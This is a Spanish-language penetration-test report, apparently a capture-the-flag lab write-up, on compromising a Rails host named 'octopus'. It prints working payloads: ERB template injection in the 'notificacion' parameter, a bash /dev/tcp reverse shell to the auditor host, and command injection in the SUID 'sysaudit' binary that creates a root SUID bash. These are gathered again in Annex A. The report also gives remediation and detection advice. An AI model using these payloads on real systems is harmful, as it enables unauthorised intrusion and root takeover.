<div class="cover">
  <div class="eyebrow">Whoami Labs · Security Assessment</div>
  <h1>OCTOPUS</h1>
  <p class="subtitle">Auditoría de seguridad y compromiso del host <code>172.17.0.2</code></p>
  <div class="cover-meta">
    <p><strong>Fecha:</strong> 7 de diciembre de 2026</p>
    <p><strong>Auditor:</strong> chifay</p>
    <p><strong>Objetivo:</strong> <code>172.17.0.2</code> — host <code>octopus</code></p>
    <p><strong>Clasificación:</strong> Crítico</p>
    <p><strong>Resultado:</strong> Compromiso total — flag capturada</p>
  </div>
</div>

<div class="toc-page">
<div class="toc-title">Contenido</div>
<div class="toc">
<ul>
<li><a href="#1-resumen-ejecutivo">1. Resumen ejecutivo</a></li>
<li><a href="#2-alcance">2. Alcance</a></li>
<li><a href="#3-superficie-de-ataque">3. Superficie de ataque</a></li>
<li><a href="#4-reconocimiento-y-enumeracion">4. Reconocimiento y enumeración</a></li>
<li><a href="#5-ejecucion-remota-de-codigo-mediante-ssti">5. Ejecución remota de código mediante SSTI</a></li>
<li><a href="#6-enumeracion-local-y-analisis-del-suid">6. Enumeración local y análisis del SUID</a></li>
<li><a href="#7-escalada-de-privilegios">7. Escalada de privilegios</a></li>
<li><a href="#8-hallazgos-adicionales">8. Hallazgos adicionales</a></li>
<li><a href="#9-matriz-de-riesgos">9. Matriz de riesgos</a></li>
<li><a href="#10-recomendaciones">10. Recomendaciones</a></li>
<li><a href="#11-conclusion">11. Conclusión</a></li>
<li><a href="#12-anexo-a-comandos-relevantes">12. Anexo A — Comandos relevantes</a></li>
<li><a href="#13-anexo-b-indicadores-y-evidencias">13. Anexo B — Indicadores y evidencias</a></li>
</ul>
</div>
</div>

# 1. Resumen ejecutivo

La auditoría del host `172.17.0.2` identificó una cadena de explotación que permite a un atacante no autenticado ejecutar código en el servidor y, posteriormente, obtener privilegios de `root`.

El punto de entrada fue la aplicación Rails publicada en el puerto `80` (`FerreMax`). El parámetro oculto `notificacion` se renderiza como una plantilla ERB del lado del servidor, lo que permite ejecutar expresiones Ruby y comandos del sistema. La explotación de esta vulnerabilidad de *Server-Side Template Injection* (SSTI) otorgó una shell como el usuario `ferremax` (uid `1000`).

Durante la enumeración local se identificó el binario `/usr/local/bin/sysaudit`, con permisos SUID y propietario `root`. El programa construye una orden de shell e interpola en ella la ruta recibida por parámetro sin sanearla. Esto permite dos efectos: lectura arbitraria de archivos con privilegios de `root` y ejecución de comandos como `root` mediante sustitución de comandos. La cadena finalizó con una shell con euid `0` y la lectura de `/root/flag.txt`.

<div class="callout critical">
  <p class="callout-title">Flag capturada</p>
  <p><code>Octopus{REDACTED}</code></p>
</div>

## Hallazgos principales

| ID | Severidad | Hallazgo | Impacto |
|---|---|---|---|
| F-01 | Crítica (9.8) | SSTI ERB en el parámetro `notificacion` de `/search` | Ejecución remota de código sin autenticación como `ferremax` |
| F-02 | Alta (7.8) | Inyección de comandos en el SUID `/usr/local/bin/sysaudit` | Escalada local de privilegios a `root` |
| F-03 | Media (5.5) | Lectura arbitraria de archivos como `root` mediante `sysaudit` | Exposición de `/root/flag.txt` y de cualquier archivo del sistema |
| F-04 | Media (5.3) | Acceso anónimo al servicio FTP | Exposición de archivos internos del proyecto |

# 2. Alcance

El alcance de la revisión fue el host `172.17.0.2`, con enumeración completa de puertos TCP y análisis de los servicios accesibles desde la red del laboratorio. La aplicación principal se ejecuta sobre Ruby on Rails y utiliza el hostname `octopus`.

La revisión cubrió las siguientes fases:

1. Reconocimiento de puertos y servicios.
2. Enumeración de la aplicación web y de sus parámetros.
3. Explotación de la vulnerabilidad de plantillas.
4. Acceso inicial y enumeración local.
5. Análisis de binarios SUID y escalada de privilegios.
6. Captura de la flag y documentación de evidencias.

# 3. Superficie de ataque

El escaneo completo de los 65.535 puertos TCP identificó siete servicios expuestos:

| Puerto | Servicio | Versión / tecnología | Observación |
|---:|---|---|---|
| 21 | FTP | vsftpd 3.0.5 | Inicio de sesión anónimo habilitado |
| 22 | SSH | OpenSSH 10.0p2 Debian | Acceso remoto; no se dispone de credenciales |
| 80 | HTTP | Ruby on Rails — FerreMax | Aplicación principal |
| 470 | HTTP | WEBrick 1.9.2 / Ruby 3.2.11 | Servicio auxiliar |
| 3000 | HTTP | Node.js / Express | Panel de administración con registro de usuarios |
| 3500 | HTTP | WEBrick 1.9.2 / Ruby 3.2.11 | Servicio de imágenes |
| 8080 | HTTP | WEBrick 1.9.2 / Ruby 3.2.11 | Servicio auxiliar |

<figure>
  <img src="../screenshots/01_nmap_full.png" alt="Escaneo completo de puertos">
  <figcaption>Figura 1. Escaneo completo de puertos TCP sobre 172.17.0.2.</figcaption>
</figure>

<figure>
  <img src="../screenshots/02_nmap_services.png" alt="Detección de versiones">
  <figcaption>Figura 2. Detección de versiones de los servicios expuestos.</figcaption>
</figure>

# 4. Reconocimiento y enumeración

## 4.1 Aplicación FerreMax

La aplicación del puerto `80` se identifica como `FerreMax`, una tienda de ferretería. La respuesta HTTP incluye la cookie de sesión `_ferremax_session`, el encabezado `x-request-id` y un token CSRF, elementos compatibles con una aplicación Ruby on Rails.

Las rutas identificadas durante la enumeración fueron:

- `/` — página principal.
- `/search` — buscador de productos.
- `/contact` — formulario de contacto.
- `/documents` — documentación.
- `/404`, `/422`, `/500` — páginas estáticas de error.
- `/robots.txt` — directivas para rastreadores.

<figure>
  <img src="../screenshots/03_web_fingerprint.png" alt="Huella web de FerreMax">
  <figcaption>Figura 3. Identificación de la aplicación, cabeceras y funcionamiento del buscador.</figcaption>
</figure>

## 4.2 Descubrimiento del parámetro oculto

El buscador acepta el parámetro `q`, que se refleja correctamente escapado y no es vulnerable. Sin embargo, un fuzzing de parámetros con un diccionario en español reveló un segundo parámetro no documentado: `notificacion`.

La comparación de tamaños de respuesta permitió separar el comportamiento base (2.224 bytes) de las respuestas que incorporaban contenido adicional. El parámetro `notificacion` apareció con un tamaño de 2.260 bytes y se reflejaba dentro del bloque `<div class="msg-box">`.

<figure>
  <img src="../screenshots/04_ffuf_param.png" alt="Descubrimiento del parámetro notificacion">
  <figcaption>Figura 4. Fuzzing de parámetros y descubrimiento de <code>notificacion</code>.</figcaption>
</figure>

# 5. Ejecución remota de código mediante SSTI

## 5.1 Confirmación de la plantilla

Al enviar una expresión Ruby en `notificacion`, el servidor la evalúa antes de devolver la respuesta. La prueba inicial con una operación aritmética confirmó la interpretación de la plantilla:

```http
GET /search?notificacion=%3C%25%3D%207*7%20%25%3E HTTP/1.1
Host: 172.17.0.2
```

Resultado:

```html
<div class="msg-box">49</div>
```

La misma posición permitió ejecutar comandos mediante la sintaxis de *backticks* de Ruby:

```bash
curl -sS -G "http://172.17.0.2/search" \
  --data-urlencode 'notificacion=<%= `id` %>'
```

Resultado:

```text
uid=1000(ferremax) gid=1000(ferremax) groups=1000(ferremax)
```

<figure>
  <img src="../screenshots/05_ssti.png" alt="Confirmación de SSTI">
  <figcaption>Figura 5. Confirmación de la evaluación ERB y ejecución de <code>id</code>.</figcaption>
</figure>

La causa raíz es la interpolación directa del valor de `notificacion` en una plantilla ERB que se renderiza del lado del servidor. No existe una lista de plantillas permitidas ni un contexto aislado que restrinja las expresiones Ruby.

## 5.2 Acceso inicial

Con la ejecución de comandos confirmada, se estableció una shell inversa hacia el host auditor en el puerto `4445`.

En el host auditor:

```bash
nc -lvnp 4445
```

Petición explotada:

```bash
curl -sS -G "http://172.17.0.2/search" \
  --data-urlencode 'notificacion=<%= system("bash -c \"bash -i >& /dev/tcp/172.17.0.1/4445 0>&1\"") %>' \
  --max-time 6
```

<figure>
  <img src="../screenshots/06_payload.png" alt="Petición con la shell inversa">
  <figcaption>Figura 6. Petición HTTP con la carga útil de shell inversa.</figcaption>
</figure>

<figure>
  <img src="../screenshots/06_revshell.png" alt="Shell inversa recibida">
  <figcaption>Figura 7. Conexión recibida y shell como <code>ferremax</code>.</figcaption>
</figure>

## 5.3 Contexto del acceso

La shell se estableció en el directorio de la aplicación, `/app/ferremax`:

```text
ferremax@octopus:/app/ferremax$
```

La identidad y el sistema operativo confirmados fueron:

```text
uid=1000(ferremax) gid=1000(ferremax) groups=1000(ferremax)
octopus
Linux octopus 7.2.15+kali-amd64 #1 SMP PREEMPT_DYNAMIC Kali 7.2.15-1kali1 (2026-11-03) x86_64 GNU/Linux
```

<figure>
  <img src="../screenshots/07_enum.png" alt="Enumeración inicial y binarios SUID">
  <figcaption>Figura 8. Identidad, sistema operativo y enumeración de binarios SUID.</figcaption>
</figure>

# 6. Enumeración local y análisis del SUID

## 6.1 Binarios SUID

La búsqueda de binarios con el bit SUID activo devolvió los binarios habituales del sistema y un ejecutable no estándar:

```text
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/su
/usr/bin/gpasswd
/usr/bin/umount
/usr/bin/mount
/usr/bin/chsh
/usr/bin/newgrp
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/local/bin/sysaudit
```

El elemento relevante es `/usr/local/bin/sysaudit`, propiedad de `root:root` y con modo `4755`:

```text
-rwsr-xr-x 1 root root 16312 Sep 22 22:46 /usr/local/bin/sysaudit
```

## 6.2 Análisis de `sysaudit`

La inspección de cadenas del binario reveló su funcionamiento y la construcción de la orden que ejecuta:

```text
Usage: %s <path>
Path too long
cd /app/ferremax && RAILS_ENV=production bundle exec rails runner "File.open('%s','r'){|f| puts f.read}" 2>/dev/null
system
```

<figure>
  <img src="../screenshots/08_suid_sysaudit.png" alt="Análisis de sysaudit">
  <figcaption>Figura 9. Permisos SUID y cadena de la orden construida por <code>sysaudit</code>.</figcaption>
</figure>

El binario recibe una ruta, la inserta dentro de una cadena que se pasa a `system()` y ejecuta Rails como `root` para imprimir el contenido del archivo. La ruta queda dentro de comillas simples en la plantilla, pero la cadena completa se entrega a `/bin/sh`, por lo que las sustituciones `$()` y los *backticks* se evalúan antes de que Rails abra el archivo.

La combinación de dos factores convierte este binario en una escalada directa:

1. El bit SUID hace que el proceso conserve el euid `0`.
2. La ruta controlada por el usuario se concatena en una orden de shell sin validación.

# 7. Escalada de privilegios

## 7.1 Lectura arbitraria de archivos como `root`

El usuario `ferremax` no puede leer directamente la flag:

```text
$ cat /root/flag.txt
cat: /root/flag.txt: Permission denied
```

Sin embargo, `sysaudit` abre el archivo con privilegios de `root`. La ejecución directa devuelve el contenido de la flag:

```bash
sysaudit /root/flag.txt
```

Resultado:

```text
Octopus{REDACTED}
```

<figure>
  <img src="../screenshots/11_suid_read.png" alt="Lectura de la flag mediante sysaudit">
  <figcaption>Figura 10. Lectura de <code>/root/flag.txt</code> como <code>ferremax</code> mediante el SUID.</figcaption>
</figure>

## 7.2 Inyección de comandos y shell de root

Para demostrar la ejecución de comandos como `root`, se utilizó una sustitución de comandos dentro de la ruta. El archivo `/etc/hostname` se usa como ruta válida para que Rails complete la lectura, mientras que la sustitución crea una copia de Bash con el bit SUID:

```bash
sysaudit '/etc/hostname$(cp /bin/bash /tmp/rootbash; chmod u+s /tmp/rootbash)'
```

El binario resultante queda propiedad de `root` y con SUID:

```text
-rwsr-xr-x 1 root root 1298416 /tmp/rootbash
```

La ejecución con `-p` conserva el euid `0`:

```bash
/tmp/rootbash -p -c 'id'
```

```text
uid=1000(ferremax) gid=1000(ferremax) euid=0(root) groups=1000(ferremax)
```

<figure>
  <img src="../screenshots/09_privesc.png" alt="Escalada de privilegios">
  <figcaption>Figura 11. Inyección de comandos en <code>sysaudit</code> y confirmación del euid <code>0</code>.</figcaption>
</figure>

## 7.3 Shell interactiva y captura de la flag

Con la copia SUID de Bash se obtuvo una shell interactiva con privilegios efectivos de `root` y se leyó la flag:

```bash
/tmp/rootbash -p -i
id
cat /root/flag.txt
```

```text
uid=1000(ferremax) gid=1000(ferremax) euid=0(root) groups=1000(ferremax)
Octopus{REDACTED}
```

<figure>
  <img src="../screenshots/10_flag.png" alt="Shell de root y flag">
  <figcaption>Figura 12. Shell con euid <code>0</code> y lectura de la flag del sistema.</figcaption>
</figure>

# 8. Hallazgos adicionales

## 8.1 Acceso anónimo al FTP

El servicio FTP permite el inicio de sesión con el usuario `anonymous` y sin contraseña. El directorio `/pub` contiene el archivo `MyApplication3.iml`, de 945 bytes, que fue descargado durante la revisión.

```text
220 (vsFTPd 3.0.5)
230 Login successful.
-rw-rw-rw- 1 101 103 945 May 31 2026 MyApplication3.iml
```

<figure>
  <img src="../screenshots/12_ftp_anon.png" alt="Acceso anónimo al FTP">
  <figcaption>Figura 13. Inicio de sesión anónimo y descarga de un archivo del directorio <code>/pub</code>.</figcaption>
</figure>

Aunque el archivo descargado no contenía credenciales aprovechables, el acceso anónimo permite inventariar y extraer archivos internos del proyecto y debe considerarse una exposición de información.

## 8.2 Panel de administración en el puerto 3000

El puerto `3000` publica un panel Node.js/Express con funciones de registro e inicio de sesión. El registro está abierto y la API entrega un token JWT con el rol `user`. No se identificó una función administrativa adicional que permitiera elevar privilegios a través de este componente, pero el panel incrementa innecesariamente la superficie de ataque y debe restringirse.

## 8.3 Servicios auxiliares

Los puertos `470`, `3500` y `8080` ejecutan instancias de WEBrick. El puerto `3500` entrega una imagen JPEG y los otros dos devuelven `Not Found` en la raíz. No se identificó una ruta de explotación adicional en estos servicios durante la revisión, pero no deberían estar expuestos fuera de la red estrictamente necesaria.

# 9. Matriz de riesgos

| ID | Vulnerabilidad | CWE | CVSS 3.1 | Vector |
|---|---|---|---|---|
| F-01 | SSTI ERB con ejecución de comandos | CWE-94 / CWE-1336 | 9.8 Crítica | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| F-02 | Inyección de comandos en binario SUID | CWE-78 | 7.8 Alta | `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| F-03 | Lectura arbitraria de archivos como root | CWE-73 / CWE-269 | 5.5 Media | `AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N` |
| F-04 | FTP anónimo | CWE-287 / CWE-306 | 5.3 Media | `AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |

La combinación de F-01 y F-02 permite un compromiso completo del host: un atacante remoto no autenticado obtiene primero una shell como `ferremax` y después privilegios de `root`.

# 10. Recomendaciones

## 10.1 Corrección de la SSTI

- No interpolar parámetros de usuario en plantillas ERB.
- Sustituir el renderizado dinámico por plantillas estáticas y variables escapadas con `ERB::Util.html_escape`.
- Si el requisito funcional exige plantillas configurables, utilizar una lista blanca de plantillas y un contexto de renderizado aislado.
- Añadir pruebas de seguridad y análisis estático (SAST) para patrones de `render inline:`, `ERB.new` y evaluación dinámica.
- Revisar todos los parámetros de la aplicación, incluidos los no documentados.

## 10.2 Corrección de `sysaudit`

- Retirar el bit SUID: `chmod u-s /usr/local/bin/sysaudit`.
- No construir órdenes de shell con entrada del usuario. Utilizar `Open3.capture3` o `system()` con un array de argumentos, sin invocar `/bin/sh`.
- Validar la ruta con `File.realpath` y una lista blanca de directorios permitidos.
- Reducir privilegios antes de abrir el archivo y ejecutar Rails con el usuario de la aplicación, no con `root`.
- Auditar el resto de binarios SUID y eliminar los que no sean imprescindibles.
- Revisar los permisos de `/tmp` y aplicar `nosuid` si la política lo permite.

## 10.3 Endurecimiento de servicios

- Deshabilitar el acceso anónimo al FTP y limitar el servicio a la red de administración.
- Restringir el panel del puerto `3000` mediante autenticación fuerte, control de acceso por red y eliminación del registro público.
- Configurar un secreto JWT robusto, rotación de tokens y validación de `iss`/`aud`.
- Exponer únicamente los servicios necesarios y segmentar la red.
- Revisar los puertos `470`, `3500` y `8080` y retirar los servicios que no formen parte de la arquitectura.
- Aplicar actualizaciones de seguridad a Rails, Ruby, Node.js, vsftpd y OpenSSH.

## 10.4 Detección y monitorización

- Alertar sobre parámetros con contenido `<%`, `%>`, `${`, backticks y operadores de sustitución de comandos.
- Monitorizar la creación de binarios SUID en `/tmp`, `/var/tmp` y `/dev/shm`.
- Registrar la ejecución de `sysaudit` y las lecturas de archivos fuera de los directorios esperados.
- Centralizar logs de la aplicación y del sistema y revisar los accesos anómalos al FTP y al panel de administración.

# 11. Conclusión

El host `172.17.0.2` presenta una cadena de explotación crítica. La aplicación FerreMax evalúa entrada controlada por el usuario como una plantilla ERB, lo que permite ejecución remota de código sin autenticación. El acceso obtenido como `ferremax` conduce a una escalada local directa por un binario SUID que ejecuta órdenes de shell con una ruta no validada.

La explotación culminó con privilegios efectivos de `root` y la captura de la flag:

```text
Octopus{REDACTED}
```

La corrección debe priorizar la eliminación de la SSTI y la retirada del bit SUID de `sysaudit`, seguida del endurecimiento de los servicios auxiliares y de la superficie de red.

# 12. Anexo A — Comandos relevantes

```bash
# Reconocimiento
nmap -Pn -p- --min-rate 1000 -T4 172.17.0.2 -oN recon/nmap_full.txt
nmap -Pn -sV -p21,22,80,470,3000,3500,8080 172.17.0.2 -oN recon/nmap_services.txt

# Enumeración del parámetro
ffuf -u "http://172.17.0.2/search?FUZZ=test" \
  -w /usr/share/seclists/Miscellaneous/Words/real_academia_espanola_RAE_spanish_105582_words.txt \
  -fs 2224 -t 150

# Confirmación de SSTI
curl -sS -G "http://172.17.0.2/search" --data-urlencode 'notificacion=<%= 7*7 %>'
curl -sS -G "http://172.17.0.2/search" --data-urlencode 'notificacion=<%= `id` %>'

# Shell inversa
nc -lvnp 4445
curl -sS -G "http://172.17.0.2/search" \
  --data-urlencode 'notificacion=<%= system("bash -c \"bash -i >& /dev/tcp/172.17.0.1/4445 0>&1\"") %>' \
  --max-time 6

# Enumeración local
id; hostname; uname -a
find / -perm -4000 -type f 2>/dev/null
ls -l /usr/local/bin/sysaudit
strings -a /usr/local/bin/sysaudit | grep -E 'Usage|Path|rails runner|system'

# Escalada de privilegios
sysaudit '/etc/hostname$(cp /bin/bash /tmp/rootbash; chmod u+s /tmp/rootbash)'
/tmp/rootbash -p -c 'id'
/tmp/rootbash -p -i
cat /root/flag.txt
```

# 13. Anexo B — Indicadores y evidencias

| Elemento | Valor |
|---|---|
| Host comprometido | `octopus` (`172.17.0.2`) |
| Usuario inicial | `ferremax` (uid `1000`) |
| Usuario final | `root` (euid `0`) |
| Ruta de la aplicación | `/app/ferremax` |
| Parámetro vulnerable | `notificacion` en `/search` |
| Binario vulnerable | `/usr/local/bin/sysaudit` (`4755 root:root`) |
| SHA-256 de `sysaudit` | `2f3374fe394abd3a5a25cbe19bf9b93227d7bdfff02943f7a4ef3f61a76ffd73` |
| SHA-256 de `/root/flag.txt` | `[redactado]` |
| Flag | `Octopus{REDACTED}` |

Los artefactos temporales creados durante la prueba de concepto (`/tmp/rootbash`, `/tmp/pwned_id.txt` y `/tmp/octopus_flag.txt`) fueron eliminados al finalizar la auditoría. En esta versión pública, la flag y el hash de la flag fueron redactados; las evidencias originales se conservaron fuera de la publicación. El binario SUID `sysaudit` permanece en el sistema y sigue permitiendo la lectura de `/root/flag.txt`, por lo que la vulnerabilidad de base no se modificó.
